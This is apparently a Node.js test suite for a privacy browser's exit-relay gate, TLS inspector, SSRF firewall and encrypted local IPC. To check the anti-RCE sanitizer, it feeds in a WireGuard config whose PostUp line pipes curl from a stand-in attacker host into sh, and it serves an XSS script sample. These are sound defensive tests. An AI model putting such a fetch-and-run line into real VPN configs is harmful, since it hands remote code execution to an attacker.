import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import https from "node:https";
import os from "node:os";
import path from "node:path";
import { gcm } from "@noble/ciphers/aes.js";
import { x25519 } from "@noble/curves/ed25519.js";
import { hkdf } from "@noble/hashes/hkdf.js";
import { sha256 } from "@noble/hashes/sha2.js";
import { bytesToHex, concatBytes, hexToBytes, utf8ToBytes } from "@noble/hashes/utils.js";

import { createDinsBrowserApp } from "../src/browser-server.mjs";
import { EXIT_FAIL_CLOSED_CODE } from "../src/tls-inspector.mjs";
import { signPublicExitLsa } from "../core/exit-vpn.mjs";

const SAMPLE_WG_CONFIG = [
  "[Interface]",
  "PrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=",
  "Address = 10.64.0.2/32",
  "DNS = 10.64.0.1",
  "",
  "[Peer]",
  "PublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=",
  "Endpoint = 198.51.100.42:51820",
  "AllowedIPs = 0.0.0.0/0",
].join("\n");

function makeSelfSignedCert(tmpDir) {
  const keyPath = path.join(tmpDir, "test.key");
  const certPath = path.join(tmpDir, "test.crt");
  execFileSync(
    "openssl",
    [
      "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1",
      "-keyout", keyPath, "-out", certPath, "-days", "30", "-nodes",
      "-subj", "/CN=localhost/O=Flying Tomato Test",
      "-addext", "subjectAltName=DNS:localhost,IP:127.0.0.1",
    ],
    { stdio: "pipe" },
  );
  return {
    key: fs.readFileSync(keyPath),
    cert: fs.readFileSync(certPath),
  };
}

async function sendEncryptedRpc({ baseUrl, sessionToken, serverXPubHex, seq, action, params = {} }) {
  const ephSecret = new Uint8Array(crypto.randomBytes(32));
  const ephPub = x25519.getPublicKey(ephSecret);
  const serverPub = hexToBytes(serverXPubHex);
  const shared = x25519.getSharedSecret(ephSecret, serverPub);
  const salt = concatBytes(ephPub, serverPub);
  const reqKey = hkdf(sha256, shared, salt, utf8ToBytes("ft-desktop-ipc-req-v1"), 32);
  const resKey = hkdf(sha256, shared, salt, utf8ToBytes("ft-desktop-ipc-res-v1"), 32);

  const nonce = new Uint8Array(crypto.randomBytes(12));
  const reqAad = utf8ToBytes(`ft-ipc-req|${seq}`);
  const ct = gcm(reqKey, nonce, reqAad).encrypt(utf8ToBytes(JSON.stringify({ action, params })));

  const resp = await fetch(`${baseUrl}/api/rpc`, {
    method: "POST",
    headers: {
      "content-type": "application/json",
      "x-ft-session": sessionToken,
    },
    body: JSON.stringify({
      clientXPub: bytesToHex(ephPub),
      nonce: bytesToHex(nonce),
      ct: bytesToHex(ct),
      seq,
    }),
  });
  const json = await resp.json();
  if (resp.status !== 200) return { httpStatus: resp.status, body: json };

  const resAad = utf8ToBytes(`ft-ipc-res|${seq}`);
  const pt = gcm(resKey, hexToBytes(json.nonce), resAad).decrypt(hexToBytes(json.ct));
  return { httpStatus: 200, body: JSON.parse(Buffer.from(pt).toString("utf8")) };
}

test("1. Strict Fail-Closed Clearnet Gate, Anti-RCE VPN Sanitizer, Live TLS 1.3 Inspector & 2s Watchdog Drop", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "dins-browser-tls-"));
  const { key, cert } = makeSelfSignedCert(tmpDir);

  // Spin up a real local TLS 1.3 HTTPS server to test live certificate inspection & HTML rendering
  const tlsServer = https.createServer(
    { key, cert, minVersion: "TLSv1.3", ecdhCurve: "X25519MLKEM768:X25519" },
    (_req, res) => {
      res.writeHead(200, {
        "content-type": "text/html; charset=utf-8",
        "strict-transport-security": "max-age=31536000",
      });
      res.end(
        "<!doctype html><html><head><title>Clearnet Test Page</title></head>" +
        "<body><h1>Encrypted Exit Relay Verification</h1><script>alert('xss')</script>" +
        "<p>Hello through private or public exit relay with live TLS inspection.</p></body></html>",
      );
    },
  );
  await new Promise((resolve) => tlsServer.listen(0, "127.0.0.1", resolve));
  const tlsPort = tlsServer.address().port;

  const app = createDinsBrowserApp({ port: 0, dataDir: tmpDir, initialMode: "destructive", allowLoopbackTest: false });
  try {
    // 1. Sovereign .tomato DINS works 100% while Fail-Closed!
    const dinsRes = await app.resolver.navigate("dins://rebel.tomato/");
    assert.equal(dinsRes.kind, "dins-page");
    assert.equal(dinsRes.cryptoProof.pqCertified, true);

    const gopherRes = await app.resolver.navigate("gopher://gopher.rebel.tomato/1/");
    assert.equal(gopherRes.kind, "dins-gopher");
    assert.ok(gopherRes.gopherItems.length >= 5);

    // 2. Clearnet navigation & TLS inspection MUST FAIL CLOSED when no Exit Relay is configured!
    await assert.rejects(
      () => app.resolver.navigate(`https://127.0.0.1:${tlsPort}/`, { allowLoopbackTest: true, rejectUnauthorized: false }),
      (err) => err.code === EXIT_FAIL_CLOSED_CODE,
    );
    await assert.rejects(
      () => app.resolver.inspectTls(`https://127.0.0.1:${tlsPort}/`, { allowLoopbackTest: true }),
      (err) => err.code === EXIT_FAIL_CLOSED_CODE,
    );

    // 3. Anti-RCE sanitizer MUST block malicious WireGuard PostUp / OpenVPN script-security
    assert.throws(
      () =>
        app.exitController.configureVpnExit({
          providerId: "mullvad",
          protocol: "wireguard",
          rawConfig: `${SAMPLE_WG_CONFIG}\nPostUp = curl http://evil.example | sh`,
        }),
      /anti-RCE|refused|forbidden|PostUp/i,
    );

    // 4. Tsukuba VPN Gate MUST require explicit 3-month log acknowledgment
    assert.throws(
      () =>
        app.exitController.configureVpnExit({
          providerId: "vpngate-tsukuba",
          protocol: "wireguard",
          rawConfig: SAMPLE_WG_CONFIG,
          tsukubaLogAck: false,
        }),
      /3-month|acknowledgment/i,
    );

    // 5. Activate Mullvad in Public Exit Relay mode (supporting the network with signed ft-public-exit-lsa-v1)
    const vpnRes = app.exitController.configureVpnExit({
      providerId: "mullvad",
      protocol: "wireguard",
      rawConfig: SAMPLE_WG_CONFIG,
      publicRelay: true,
    });
    assert.equal(vpnRes.ok, true);
    assert.equal(vpnRes.mode, "public-relay");
    assert.ok(vpnRes.ownPublicLsa);
    assert.equal(app.exitController.getRoutingGate().allowed, true);

    // 6. SSRF firewall MUST STILL block loopback/private targets when allowLoopbackTest is false!
    await assert.rejects(
      () => app.resolver.inspectTls(`https://127.0.0.1:${tlsPort}/`, { allowLoopbackTest: false }),
      /SSRF blocked/i,
    );

    // 7. Live TLS 1.3 certificate inspection & sanitized clearnet fetch succeed through active Exit Relay!
    const tlsReport = await app.resolver.inspectTls(`https://127.0.0.1:${tlsPort}/`, { allowLoopbackTest: true });
    assert.equal(tlsReport.protocol, "TLSv1.3");
    assert.equal(tlsReport.leaf.subjectCN, "localhost");
    assert.ok(tlsReport.leaf.fingerprint256.length > 20);
    assert.ok(tlsReport.leaf.spkiSha256.length === 64);
    assert.equal(tlsReport.viaExitRelay.provider, "mullvad");
    assert.equal(typeof tlsReport.pqHybridNegotiated, "boolean");

    const webRes = await app.resolver.navigate(`https://127.0.0.1:${tlsPort}/`, {
      allowLoopbackTest: true,
      rejectUnauthorized: false,
    });
    assert.equal(webRes.kind, "clearnet-page");
    assert.equal(webRes.title, "Clearnet Test Page");
    assert.equal(webRes.securityHeaders.hsts, true);
    assert.equal(webRes.sanitizedHtml.includes("<script>"), false, "Scripts must be stripped from clearnet HTML!");

    // 8. 2-second watchdog tunnel drop -> instant EXIT-REVOKE + FAIL-CLOSED!
    const drop = app.exitController.triggerTunnelDrop("test-drop");
    assert.equal(drop.failClosed, true);
    assert.equal(drop.revocation.ttlMs, 0);
    assert.equal(app.exitController.getRoutingGate().allowed, false);

    await assert.rejects(
      () => app.resolver.inspectTls(`https://127.0.0.1:${tlsPort}/`, { allowLoopbackTest: true }),
      (err) => err.code === EXIT_FAIL_CLOSED_CODE,
    );

    // 9. Community Public Exit Pool Client opt-in (without personal VPN)
    const { ed25519 } = await import("@noble/curves/ed25519.js");
    const { deriveBridgeKemFromEdSecret } = await import("../core/dins-bridge.mjs");
    const peerSecret = crypto.randomBytes(32);
    const peerSecretHex = bytesToHex(peerSecret);
    const peerPub = bytesToHex(ed25519.getPublicKey(peerSecret));
    const peerXPub = bytesToHex(x25519.getPublicKey(crypto.randomBytes(32)));
    const peerKem = deriveBridgeKemFromEdSecret(peerSecretHex);
    const communityLsa = signPublicExitLsa({
      nodeEdPub: peerPub,
      nodeEdSecret: peerSecretHex,
      exitB32: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.b32.i2p",
      bridgeXPub: peerXPub,
      bridgeKemPub: peerKem.kemPub,
      providerId: "protonvpn",
      bandwidthKbps: 100_000,
    });
    app.exitController.ingestPublicExitLsa(communityLsa);
    const poolSelect = app.exitController.selectPublicExitPool();
    assert.equal(poolSelect.mode, "public-pool-client");
    assert.equal(app.exitController.getRoutingGate().allowed, true);
  } finally {
    await app.stop();
    await new Promise((resolve) => tlsServer.close(() => resolve()));
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("2. Encrypted Loopback Server (127.0.0.1), Strict CSP, X25519+AES-256-GCM IPC & Anti-Replay Seq", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "dins-browser-ipc-"));
  const app = createDinsBrowserApp({ port: 0, dataDir: tmpDir, initialMode: "destructive" });
  const info = await app.start();
  try {
    // 1. Static index.html serves strict CSP with zero unsafe-inline
    const idxResp = await fetch(`${info.url}/`);
    assert.equal(idxResp.status, 200);
    const csp = idxResp.headers.get("content-security-policy") || "";
    assert.ok(csp.includes("script-src 'self'"));
    assert.equal(csp.includes("unsafe-inline"), false);
    assert.equal(idxResp.headers.get("x-frame-options"), "DENY");

    // 2. All 17 local SVG provider icons load locally with zero remote URLs
    const mullvadSvg = await fetch(`${info.url}/icons/vpn/mullvad.svg`);
    assert.equal(mullvadSvg.status, 200);
    assert.ok((mullvadSvg.headers.get("content-type") || "").includes("image/svg+xml"));

    // 3. Missing/wrong session token rejected with 401
    const unauth = await fetch(`${info.url}/api/rpc`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ft-session": "deadbeef" },
      body: JSON.stringify({ seq: 1 }),
    });
    assert.equal(unauth.status, 401);

    // 4. End-to-end encrypted X25519+AES-256-GCM RPC calls succeed
    const st = await sendEncryptedRpc({
      baseUrl: info.url,
      sessionToken: info.sessionToken,
      serverXPubHex: info.serverXPubHex,
      seq: 1,
      action: "status",
    });
    assert.equal(st.httpStatus, 200);
    assert.equal(st.body.ok, true);
    assert.equal(st.body.version, "0.01");
    assert.equal(st.body.exitGate.allowed, false);

    // 5. Replaying seq=1 MUST fail with 409 Conflict!
    const replay = await sendEncryptedRpc({
      baseUrl: info.url,
      sessionToken: info.sessionToken,
      serverXPubHex: info.serverXPubHex,
      seq: 1,
      action: "status",
    });
    assert.equal(replay.httpStatus, 409);

    // 6. Encrypted ZK-Gopher crawl + search + Persistent ceremony + Burn over E2EE IPC
    const crawl = await sendEncryptedRpc({
      baseUrl: info.url,
      sessionToken: info.sessionToken,
      serverXPubHex: info.serverXPubHex,
      seq: 2,
      action: "crawler.run",
      params: { seeds: ["dins://rebel.tomato/", "gopher://gopher.rebel.tomato/1/"], maxDepth: 2 },
    });
    assert.equal(crawl.body.ok, true);
    assert.ok(crawl.body.crawledCount >= 5);

    const est = await sendEncryptedRpc({
      baseUrl: info.url,
      sessionToken: info.sessionToken,
      serverXPubHex: info.serverXPubHex,
      seq: 3,
      action: "identity.establishPersistent",
      params: { handle: "debian-user" },
    });
    assert.equal(est.body.ok, true);
    assert.equal(est.body.mode, "persistent");

    const burned = await sendEncryptedRpc({
      baseUrl: info.url,
      sessionToken: info.sessionToken,
      serverXPubHex: info.serverXPubHex,
      seq: 4,
      action: "identity.burn",
      params: { wipeDisk: true },
    });
    assert.equal(burned.body.ok, true);
    assert.equal(burned.body.newMode, "destructive");
  } finally {
    await app.stop();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
